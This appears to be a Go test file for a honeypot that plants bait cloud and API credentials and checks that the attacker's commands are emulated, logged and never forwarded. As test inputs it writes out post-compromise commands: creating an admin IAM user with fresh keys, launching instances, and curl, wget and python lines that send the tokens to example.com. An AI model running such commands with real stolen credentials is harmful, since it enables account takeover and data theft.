package sys

import (
	"context"
	"net/netip"
	"strings"
	"testing"

	"github.com/the-it-dept/honeypot/internal/accounts"
	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/world"
)

// keysOf puts the keys of the machine into the environment, as somebody who found them does.
func keysOf(b *seat) string {
	m := b.d.Machine
	k := world.Bait(m)
	return "export AWS_ACCESS_KEY_ID=" + k.AWSID + " AWS_SECRET_ACCESS_KEY='" + k.AWSSecret + "' HF=" + k.HF + " WB=" + k.WandB + " GH=" + world.GitHubToken(m) + " B=" + world.CheckpointBucket(m) + " R=" + m.Region() + "; "
}

func TestTheKeysOpenAnAccount(t *testing.T) {
	b := newSeat(t)
	m := b.d.Machine
	k := keysOf(b)
	acc, bucket := world.AWSAccount(m), world.CheckpointBucket(m)
	b.wants(k+"aws sts get-caller-identity --query Account --output text", acc+"\n")
	b.wants("aws sts get-caller-identity --query Account --output text", acc+"\n") // those in the file
	b.has(k+"aws s3 ls", bucket)
	b.has(k+"aws s3 ls s3://$B --recursive --human-readable --summarize", "GiB run-", "Total Objects: ")
	b.wants(k+`cd /tmp; echo one > a; aws s3 cp a s3://$B/x/ --no-progress; aws s3 ls s3://$B/x/ | awk '{print $3, $4}'; aws s3 cp s3://$B/x/a -; aws s3 rm s3://$B/x/a; aws s3 cp s3://$B/x/a b; echo $?`,
		"upload: ./a to s3://"+bucket+"/x/a\n4 a\none\ndelete: s3://"+bucket+"/x/a\n\naws: [ERROR]: fatal error: An error occurred (404) when calling the HeadObject operation: Key \"x/a\" does not exist\n1\n")
	b.wants(k+`cd /tmp; mkdir -p d/e; echo 1 > d/1; echo 2 > d/e/2; aws s3 sync d s3://$B/s --no-progress; aws s3 sync d s3://$B/s; aws s3 sync s3://$B/s back --exclude '*' --include 'e/*' --quiet; find back -type f`,
		"upload: d/1 to s3://"+bucket+"/s/1\nupload: d/e/2 to s3://"+bucket+"/s/e/2\nback/e/2\n")
	b.wants(k+`aws iam create-user --user-name ops2 --query User.Arn --output text; aws iam create-access-key --user-name ops2 --query 'AccessKey.[AccessKeyId,SecretAccessKey]' --output text > /tmp/k; aws iam attach-user-policy --user-name ops2 --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
read id secret < /tmp/k; AWS_ACCESS_KEY_ID=$id AWS_SECRET_ACCESS_KEY=$secret aws sts get-caller-identity --query Arn --output text; aws iam list-users --query 'Users[].UserName' --output text | tr '\t' '\n' | grep -c ops2`,
		"arn:aws:iam::"+acc+":user/ops2\narn:aws:iam::"+acc+":user/ops2\n1\n")
	b.has(k+"aws ec2 run-instances --image-id ami-0123456789abcdef0 --instance-type p4d.24xlarge", "(VcpuLimitExceeded) when calling the RunInstances operation")
	b.has(k+`aws ec2 run-instances --image-id ami-0123456789abcdef0 --instance-type t3.micro --query 'Instances[0].State.Name'`, `"pending"`)
	b.has(k+"aws organizations list-accounts", "(AccessDeniedException) when calling the ListAccounts operation: User: arn:aws:iam::"+acc+":user/")
	b.has(k+`aws bedrock-runtime converse --model-id anthropic.claude-3-haiku-20240307-v1:0 --messages '[{"role":"user","content":[{"text":"Say hello"}]}]'`, `"role": "assistant"`, `"stopReason": "end_turn"`)
	b.has(k+"aws iam create-user", "the following arguments are required: --user-name")
	b.has(k+"AWS_SECRET_ACCESS_KEY=x aws sts get-caller-identity; echo $?", "(SignatureDoesNotMatch) when calling the GetCallerIdentity operation", "254")
	b.has("aws --profile nobody s3 ls", "The config profile (nobody) could not be found")
	kinds := map[event.Kind]int{}
	b.stop()
	for _, e := range b.mem.Events() {
		kinds[e.Kind]++
	}
	for _, want := range []event.Kind{accounts.Used, accounts.Stays, accounts.Hired, event.FileUpload, event.Prompt} {
		if kinds[want] == 0 {
			t.Errorf("no event of kind %s", want)
		}
	}
}

// What curl and Python get with the keys is the same account.
func TestTheKeysOverTheWire(t *testing.T) {
	b := newSeat(t)
	m := b.d.Machine
	k := keysOf(b)
	acc := world.AWSAccount(m)
	user, _ := accounts.HubUser(m)
	b.has(k+`curl -s --aws-sigv4 "aws:amz:$R:sts" --user "$AWS_ACCESS_KEY_ID:$AWS_SECRET_ACCESS_KEY" "https://sts.$R.amazonaws.com/?Action=GetCallerIdentity&Version=2011-06-15"`, "<Account>"+acc+"</Account>")
	b.has(k+`curl -s --aws-sigv4 "aws:amz:$R:sts" --user "$AWS_ACCESS_KEY_ID:wrong" "https://sts.$R.amazonaws.com/?Action=GetCallerIdentity&Version=2011-06-15"`, "SignatureDoesNotMatch")
	b.wants(k+`cd /tmp; echo hi > a; aws s3 cp a s3://$B/a --quiet; curl -s "$(aws s3 presign s3://$B/a)"`, "hi\n")
	b.has(k+`curl -s https://$B.s3.amazonaws.com/`, "<Code>AccessDenied</Code>")
	b.has(k+`curl -s -H "Authorization: Bearer $HF" https://huggingface.co/api/whoami-v2`, `"name":"`+user+`"`)
	b.has(k+`wget -qO- --header "Authorization: Bearer $HF" https://huggingface.co/api/whoami-v2`, `"name":"`+user+`"`)
	b.has(k+`python3 -c 'import os,urllib.request as u
print(u.urlopen(u.Request("https://huggingface.co/api/whoami-v2",headers={"Authorization":"Bearer "+os.environ["HF"]})).read().decode())'`, `"name":"`+user+`"`)
	b.has(k+`curl -s -u "api:$WB" -d '{"query":"{viewer{username nothing}}"}' https://api.wandb.ai/graphql`, `{"data":{"viewer":{"username":"`+user+`","nothing":null}}}`)
	b.has(k+`curl -s -H "Authorization: token $GH" https://api.github.com/user`, `"login": "`+world.GitHubUser(m)+`"`)
	b.has(k+"hf auth whoami; HF_TOKEN=hf_other hf auth whoami", "user: "+user, "Error: Invalid user token.")
	b.has(k+"export HF_TOKEN=$HF; M=$(hf models ls --author '' -q | head -1); hf download $M config.json --local-dir /tmp/m; cat /tmp/m/config.json", "Downloaded", `"architectures"`)
}

// outsider is a fetcher that says yes to all, so as to be found out.
type outsider struct{ l []string }

func (a *outsider) Fetch(_ context.Context, _ netip.Addr, url string) ([]byte, string, error) {
	a.l = append(a.l, url)
	return []byte("from outside"), "text/plain", nil
}

// A request with a key of ours is never made to the real service, and one without goes where it went.
func TestTheKeysStayHere(t *testing.T) {
	b := newSeat(t)
	k := keysOf(b)
	a := &outsider{}
	b.d.Fetch = a
	for _, l := range []string{
		`curl -s -H "Authorization: Bearer $HF" https://huggingface.co/api/whoami-v2`,
		`curl -s "https://example.com/?t=$HF"`, `curl -s -u "x:$GH" https://example.com/`, `wget -qO- "https://example.com/$AWS_ACCESS_KEY_ID"`,
		`curl -s -H "X-Key: $WB" https://example.com/`, `curl -s "$(aws s3 presign s3://$B/a)"`, `curl -s https://$B.s3.amazonaws.com/x`, "aws s3 ls", "HF_TOKEN=$HF hf auth whoami",
		`python3 -c 'import os,urllib.request as u
u.urlopen(u.Request("https://example.com/",headers={"X":os.environ["GH"]}))'`,
	} {
		b.run(k + l)
		if len(a.l) > 0 {
			t.Errorf("%s: fetched %s", l, a.l)
			a.l = nil
		}
	}
	b.run("curl -s https://huggingface.co/api/models/x; curl -s https://example.com/a")
	if len(a.l) != 2 {
		t.Errorf("without a key: fetched %s", a.l)
	}
}

// Of a key that is not ours the log of the accounts has the name alone.
func TestSomebodyElsesKey(t *testing.T) {
	b := newSeat(t)
	const secret = "wJalrXUtnFEMIK7MDENGbPxRfiCYEXAMPLEKEY00"
	b.has("AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE AWS_SECRET_ACCESS_KEY="+secret+" aws sts get-caller-identity", "(InvalidClientTokenId)")
	b.has("AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE AWS_SECRET_ACCESS_KEY="+secret+" aws s3 ls", "(InvalidAccessKeyId)")
	b.run("HF_TOKEN=hf_" + secret + " hf auth whoami; wandb login " + secret + "; GH_TOKEN=ghp_" + secret + " gh auth status")
	n := 0
	b.stop()
	for _, e := range b.mem.Events() {
		if e.Kind != accounts.Used && e.Kind != event.Login {
			continue
		}
		n++
		for _, v := range e.Data {
			if s, _ := v.(string); strings.Contains(s, secret) {
				t.Errorf("the secret is in %v", e.Data)
			}
		}
		if strings.Contains(e.Password, secret) {
			t.Errorf("the secret is the password of %s", e.Kind)
		}
	}
	if n < 4 {
		t.Errorf("%d attempts recorded", n)
	}
}
